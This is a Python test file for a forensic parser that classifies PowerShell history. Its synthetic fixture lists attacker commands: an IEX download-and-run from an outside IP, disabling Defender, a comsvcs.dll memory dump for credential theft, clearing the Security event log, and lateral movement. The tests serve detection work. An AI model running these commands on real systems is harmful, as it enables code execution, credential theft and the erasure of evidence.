"""PowerShell PSReadLine history parser on SYNTHETIC text written for these tests (one command per line, backtick continuation as PSReadLine
saves multi-line input): FIXTURE tests, not a history file copied from a real system."""
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import pshistory as P  # noqa: E402

HIST = "\n".join([
    "Get-Process",
    "Get-ChildItem C:\\Users",
    "$svc = Get-Service",
    "cd C:\\Temp",
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1?key=abc123')",
    "Invoke-Command -ComputerName dc01 `",
    "  -ScriptBlock { whoami /all }",
    "$p = ConvertTo-SecureString 'Hunter2pass' -AsPlainText -Force",
    "Set-MpPreference -DisableRealtimeMonitoring $true",
    "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\l.dmp full",
    "wevtutil cl Security",
    "net group \"Domain Admins\" /domain",
    "",
]).encode()


class Detect(unittest.TestCase):
    def test_classifier(self):
        self.assertEqual(classify_head(HIST, len(HIST))["evidence_type"], "windows_powershell_history")
        bom = b"\xef\xbb\xbf" + HIST
        self.assertEqual(P.detect(bom)[0], "windows_powershell_history")
        self.assertEqual(P.detect(b"\xff\xfe" + HIST.decode().encode("utf-16-le")), None)        # NULs in the head: not taken for text
        self.assertEqual(P.parse(b"\xff\xfe" + HIST.decode().encode("utf-16-le"))["commands"], 11)

    def test_not_powershell(self):
        for t in (b"Get-Process\nls -la\nmake all\ngcc -o a a.c\nvim x\nsudo apt update\n",       # one cmdlet in shell history
                  b"Dear team,\nGet-well soon cards are on the desk.\nThanks\n",
                  b"#1700000000\nls\n#1700000001\nGet-Process\n"):
            self.assertIsNone(P.detect(t), t)


class Parse(unittest.TestCase):
    def test_classes_continuation_and_redaction(self):
        p = P.parse(HIST)
        self.assertEqual((p["commands"], p["lines"], p["truncated"]), (11, 12, False))
        by = {f["line"]: f for f in p["flagged"]}
        self.assertEqual(by[5]["classes"], ["in_memory_execution", "download"])
        self.assertEqual(by[5]["ips"], ["198.51.100.7"])
        self.assertIn("?[QUERY]", by[5]["command"])
        self.assertEqual(sorted(by[6]["classes"]), ["discovery", "lateral_movement"])          # joined continuation line keeps its first line number
        self.assertIn("-ScriptBlock", by[6]["command"])
        self.assertEqual(by[9]["classes"], ["defense_evasion"])
        self.assertEqual(by[10]["classes"], ["credential_access"])
        self.assertEqual(by[11]["classes"], ["anti_forensics"])
        self.assertEqual(by[12]["classes"], ["discovery"])
        self.assertNotIn(8, by)
        self.assertNotIn("Hunter2pass", repr(p))
        self.assertIn("'[REDACTED]'", next(x["command"] for x in p["last"] if x["line"] == 8))
        self.assertEqual(p["class_counts"]["discovery"], 2)
        self.assertEqual(p["flagged_total"], 6)

    def test_bounds_and_empty(self):
        with self.assertRaises(ValueError):
            P.parse(b"\n\n  \n")
        big = ("Get-Date\n" * (P.MAX_LINES + 5)).encode()
        p = P.parse(big)
        self.assertTrue(p["truncated"])
        self.assertEqual(p["commands"], P.MAX_LINES)
        self.assertEqual(len(p["last"]), 30)
        many = ("iex $x\n" * (P.MAX_FLAGGED + 10)).encode()
        p = P.parse(many)
        self.assertEqual((len(p["flagged"]), p["flagged_total"]), (P.MAX_FLAGGED, P.MAX_FLAGGED + 10))


if __name__ == "__main__":
    unittest.main()
